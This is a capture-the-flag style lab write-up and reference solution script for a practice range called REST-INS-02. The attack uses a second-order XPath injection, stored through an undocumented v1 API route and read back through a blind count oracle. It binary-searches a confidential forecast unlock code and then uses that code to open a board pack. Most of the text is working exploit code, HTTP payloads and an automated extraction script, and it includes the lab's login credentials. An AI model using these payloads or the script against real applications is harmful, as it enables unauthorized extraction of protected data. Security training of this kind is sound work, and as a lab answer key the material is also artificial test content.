# REST-INS-02 · Analytics digests to the board forecast

**Goal:** open the FY2027 board forecast with its unlock code and read the per-reset reference of its board pack.
**Engine:** JDK 21.0.13 JAXP, XPath 1.0. **API:** `POST http://127.0.0.1:8780/api/v1/digests/{id}` (undocumented), the page
`/analytics/digests/{id}`, then `POST http://127.0.0.1:8780/api/v2/forecasts/FY2027/unlock`.
**Chain:** the digests page's script (way in) → a stored segment through the v1 route (REST, second order) → a
count-only page (blind) → the unlock API (REST).

1. **Way in.** Sign in to the portal as `leo.martins` and open **Analytics → Email digests**
   (`/analytics/digests`):

   ```bash
   CSRF=$(curl -s -c jar -b jar http://127.0.0.1:8780/login | sed -nE 's/.*name="csrf_token" value="([^"]+)".*/\1/p')
   curl -s -c jar -b jar -o /dev/null --data-urlencode username=leo.martins --data-urlencode 'password=NexaCorp!2026' \
        --data-urlencode "csrf_token=$CSRF" http://127.0.0.1:8780/login
   ```

   The page loads `/static/js/hard-crm-digests.js`. Its form posts JSON to `SAVE_URL = "/api/v1/digests"` (and to
   `/api/v1/digests/<id>` for an existing digest) with the session cookie and the page's CSRF token in
   `X-CSRF-Token`. `/api/v2/openapi.json` documents only `GET` and `POST /digests`, and `POST /api/v2/digests` with
   `"segment": "Gold'"` gets `400 invalid_request` ("segment must be one of Standard, Silver, Gold or Strategic.").
2. **Second order.** The v1 route stores what it is sent:

   ```http
   POST /api/v1/digests HTTP/1.1
   Host: 127.0.0.1:8780
   Cookie: nexacorp_portal_sid=…
   X-CSRF-Token: <csrf_token from the page>
   Content-Type: application/json

   {"name": "Board pack check", "segment": "Gold", "schedule": "Mondays 07:00"}
   ```

   ```bash
   CSRF=$(curl -s -b jar http://127.0.0.1:8780/analytics/digests | sed -nE 's/.*name="csrf_token" value="([^"]+)".*/\1/p' | head -1)
   curl -s -b jar -H "X-CSRF-Token: $CSRF" -H 'Content-Type: application/json' \
        --data '{"name": "Board pack check", "segment": "Gold", "schedule": "Mondays 07:00"}' http://127.0.0.1:8780/api/v1/digests
   ```

   The answer is `201 {"digestId": "D-0104", …}`. `/analytics/digests/D-0104` shows "12 active customers match
   this digest". Save `Gold'` through `POST /api/v1/digests/D-0104`: it is accepted, and the page now says "The
   preview is not available for this digest." The stored segment is pasted into the preview's query,
   `count(/crm/customers/customer[@segment='<segment>' and @status='active'])`.
3. **Blind.** Store `Gold' and 1=1 and 'a'='a` (the page shows 12) and `Gold' and 1=2 and 'a'='a` (the page shows
   0). That is a one-bit oracle: store `Gold' and (<condition>) and 'a'='a`, reload the page, and the condition is
   true when the count is 12. Confirm where the code is: `count(/crm/finance/forecasts/forecast[@id='FY2027'])=1`
   is true, and `count(/crm/finance/forecasts/forecast[@id='FY2027']/@unlock-code)=1` too.
   `string-length(/crm/finance/forecasts/forecast[@id='FY2027']/@unlock-code)>=8` is true and `>=9` false: the code has 8 characters. The unlock operation in
   `/api/v2/openapi.json` documents them: `^[A-HJ-NP-Z2-9]{8}$`, the 32 characters `ABCDEFGHJKLMNPQRSTUVWXYZ23456789`.
   For each position i, binary-search the character's index in that alphabet, five questions per character:

   ```http
   POST /api/v1/digests/D-0104 HTTP/1.1
   Host: 127.0.0.1:8780
   Cookie: nexacorp_portal_sid=…
   X-CSRF-Token: <csrf_token>
   Content-Type: application/json

   {"name": "Board pack check", "segment": "Gold' and (string-length(substring-before('ABCDEFGHJKLMNPQRSTUVWXYZ23456789',substring(/crm/finance/forecasts/forecast[@id='FY2027']/@unlock-code,1,1)))>=16) and 'a'='a", "schedule": "Mondays 07:00"}
   ```

   then `GET /analytics/digests/D-0104` and read the count (also in `data-matches`). About 50 conditions, two
   requests each, read the code; check it with `/crm/finance/forecasts/forecast[@id='FY2027']/@unlock-code='<code>'`.
4. **The board pack.** Unlock the forecast (ten attempts per five minutes):

   ```http
   POST /api/v2/forecasts/FY2027/unlock HTTP/1.1
   Host: 127.0.0.1:8780
   Cookie: nexacorp_portal_sid=…
   X-CSRF-Token: <csrf_token>
   Content-Type: application/json

   {"code": "<the 8 characters>"}
   ```

   ```bash
   curl -s -b jar -H "X-CSRF-Token: $CSRF" -H 'Content-Type: application/json' \
        --data '{"code": "<the 8 characters>"}' http://127.0.0.1:8780/api/v2/forecasts/FY2027/unlock
   ```

   The answer is `{"forecast": {"id": "FY2027", "title": "FY2027 budget and three-year plan", "status":
   "board-only"}, "board_pack": {"reference": "FCR-…", "pages": 58}}`. That is the reference; the lab is solved.
5. The patched build accepts only the four segments on every route (the v1 save gets `400`) and binds the stored
   segment as `$segment` in the preview.

## Solution script

The complete solution, Python 3 standard library only. Run it against your range with `python3 solution.py --url http://127.0.0.1:8780 --password '<lab account password>'` (the password is on the dashboard's Accounts page). It prints one JSON line when it worked.

```python
#!/usr/bin/env python3
"""REST-INS-02 reference solution: analytics digests to the board forecast.

1. Page: sign in to the portal as leo.martins (analytics) and open Analytics > Email digests. The page's script
   saves digests through POST /api/v1/digests[/<id>], a route the OpenAPI description leaves out. The documented
   POST /api/v2/digests refuses any segment but the four names.
2. REST v1, second order: v1 stores the segment as sent.
3. Page, blind: /analytics/digests/<id> counts the active customers of the stored segment and shows only the count.
   `Gold' and (<condition>) and 'a'='a` keeps the Gold count when the condition is true and gives 0 when it is
   false. Update the digest and reload the page to read the forecast's unlock code one answer at a time (the
   unlock operation in /api/v2/openapi.json documents the code's characters).
4. REST v2: POST /api/v2/forecasts/FY2027/unlock with the code returns the board pack reference.

Python 3 standard library only. Usage: solution.py [--url http://127.0.0.1:8780] [--password <password>]
"""
import argparse
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

LAB = "REST-INS-02"
USERNAME = "leo.martins"
FORECAST = "FY2027"
CODE_PATH = f"/crm/finance/forecasts/forecast[@id='{FORECAST}']/@unlock-code"


def log(message):
    print(f"[{LAB}] {message}", file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": LAB, **fields}))
    sys.exit(0 if ok else 1)


class Portal:
    """A cookie session: pages, and the JSON routes the pages' scripts call (with the CSRF header)."""

    def __init__(self, base):
        self.base = base.rstrip("/")
        self.csrf = ""
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.requests = 0

    def call(self, method, path, body=None, content_type=None, accept="text/html"):
        headers = {"Accept": accept}
        if content_type:
            headers["Content-Type"] = content_type
        if method != "GET" and self.csrf:
            headers["X-CSRF-Token"] = self.csrf
        data = body.encode("utf-8") if isinstance(body, str) else body
        req = urllib.request.Request(self.base + path, data=data, method=method, headers=headers)
        self.requests += 1
        try:
            with self.opener.open(req, timeout=20) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode("utf-8", "replace")
        except (urllib.error.URLError, OSError) as err:
            finish(False, reason=f"cannot reach {self.base}: {getattr(err, 'reason', err)}")

    def post_json(self, path, payload):
        status, text = self.call("POST", path, json.dumps(payload), "application/json", "application/json")
        try:
            return status, json.loads(text)
        except ValueError:
            return status, {}


def alphabet_of(pattern):
    """The characters of the first [...] class of a pattern such as ^[A-HJ-NP-Z2-9]{8}$."""
    found = re.search(r"\[([^\]]+)\]", pattern or "")
    if not found:
        return ""
    chars, spec, i = "", found.group(1), 0
    while i < len(spec):
        if i + 2 < len(spec) and spec[i + 1] == "-":
            chars += "".join(chr(c) for c in range(ord(spec[i]), ord(spec[i + 2]) + 1))
            i += 3
        else:
            chars += spec[i]
            i += 1
    return chars


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8780")
    parser.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = parser.parse_args()
    if not args.password:
        print("Give --password or set LAB_ACCOUNT_PASSWORD (the lab account password from the dashboard).",
              file=sys.stderr)
        sys.exit(2)
    p = Portal(args.url)

    # 1. Sign in; the digests page and its script give the save route and the CSRF token.
    status, text = p.call("GET", "/login")
    csrf = re.search(r'name="csrf_token" value="([^"]+)"', text)
    if not csrf:
        finish(False, reason=f"no sign-in form (HTTP {status})")
    form = urllib.parse.urlencode({"username": USERNAME, "password": args.password, "csrf_token": csrf.group(1)})
    status, text = p.call("POST", "/login", form, "application/x-www-form-urlencoded")
    if status != 200 or 'name="password"' in text:
        finish(False, reason=f"portal sign-in failed (HTTP {status})")
    status, page = p.call("GET", "/analytics/digests")
    csrf = re.search(r'name="csrf_token" value="([^"]+)"', page)
    script = re.search(r'<script src="([^"]*digests[^"]*\.js)"', page)
    if status != 200 or not csrf or not script:
        finish(False, reason=f"the Email digests page or its script is missing (HTTP {status})")
    p.csrf = csrf.group(1)
    status, source = p.call("GET", script.group(1), accept="*/*")
    route = re.search(r'["\'](/api/v1/[a-z/-]+)["\']', source)
    if not route:
        finish(False, reason="the page script names no save route")
    route = route.group(1)
    log(f"{script.group(1)} saves digests through {route}")
    status, body = p.post_json("/api/v2/digests", {"name": "Gold check", "segment": "Gold'",
                                                   "schedule": "Mondays 07:00"})
    log(f"documented POST /api/v2/digests with segment Gold': HTTP {status} {(body.get('error') or {}).get('code')}")

    # The unlock operation documents the code's format: the alphabet for the extraction.
    status, text = p.call("GET", "/api/v2/openapi.json", accept="application/json")
    try:
        unlock = json.loads(text)["paths"]["/forecasts/{id}/unlock"]["post"]
        pattern = unlock["requestBody"]["content"]["application/json"]["schema"]["properties"]["code"]["pattern"]
    except (ValueError, KeyError, TypeError):
        finish(False, reason=f"the unlock operation is not in /api/v2/openapi.json (HTTP {status})")
    alphabet = alphabet_of(pattern)
    log(f"unlock codes match {pattern}: {len(alphabet)} characters")

    # 2. A digest saved through v1, then 3. the blind oracle on its page.
    status, body = p.post_json(route, {"name": "Board pack check", "segment": "Gold", "schedule": "Mondays 07:00"})
    digest = body.get("digestId")
    if status != 201 or not digest:
        finish(False, reason=f"the v1 route did not save a digest (HTTP {status})")
    log(f"digest {digest} saved through v1")

    def count(segment):
        status, body = p.post_json(f"{route}/{digest}", {"name": "Board pack check", "segment": segment,
                                                         "schedule": "Mondays 07:00"})
        if status != 200:
            finish(False, reason=f"the segment was refused when saved (HTTP {status}: "
                                 f"{(body.get('error') or {}).get('message')})")
        status, html = p.call("GET", f"/analytics/digests/{digest}")
        found = re.search(r'data-matches="(\d+)"', html)
        return int(found.group(1)) if status == 200 and found else None

    def ask(condition):
        return count(f"Gold' and ({condition}) and 'a'='a") == baseline

    baseline = count("Gold")
    if not baseline:
        finish(False, reason=f"the Gold digest matches no customers ({baseline})")
    yes, no = count("Gold' and 1=1 and 'a'='a"), count("Gold' and 1=2 and 'a'='a")
    log(f"Gold matches {baseline}; with 1=1: {yes}; with 1=2: {no}")
    if yes != baseline or no == baseline:
        finish(False, reason="the stored segment is compared as text: the oracle does not flip")
    if not ask(f"count(/crm/finance/forecasts/forecast[@id='{FORECAST}'])=1"):
        finish(False, reason=f"no forecast {FORECAST} in the data")

    low, high = 0, 64                                   # the code's length: string-length(...) >= mid?
    while high - low > 1:
        mid = (low + high) // 2
        low, high = (mid, high) if ask(f"string-length({CODE_PATH})>={mid}") else (low, mid)
    length = low
    if not length:
        finish(False, reason="the forecast has no unlock code")
    log(f"the unlock code has {length} characters")
    code = ""
    for i in range(1, length + 1):
        char = f"substring({CODE_PATH},{i},1)"
        low, high = 0, len(alphabet)                    # position of the character in the alphabet
        while high - low > 1:
            mid = (low + high) // 2
            index = f"string-length(substring-before('{alphabet}',{char}))"
            low, high = (mid, high) if ask(f"{index}>={mid}") else (low, mid)
        code += alphabet[low]
        log(f"code so far: {code}")
    if not ask(f"{CODE_PATH}='{code}'"):
        finish(False, reason=f"the code read back as {code} does not match")
    log(f"unlock code {code} ({p.requests} requests)")

    # 4. The board pack.
    status, body = p.post_json(f"/api/v2/forecasts/{FORECAST}/unlock", {"code": code})
    reference = (body.get("board_pack") or {}).get("reference")
    if status != 200 or not reference:
        finish(False, reason=f"the unlock failed (HTTP {status}: {(body.get('error') or {}).get('message')})")
    log(f"{(body.get('forecast') or {}).get('title')}: board pack {reference}")
    finish(True, forecast_reference=reference, unlock_code=code, digest=digest)


if __name__ == "__main__":
    main()
```
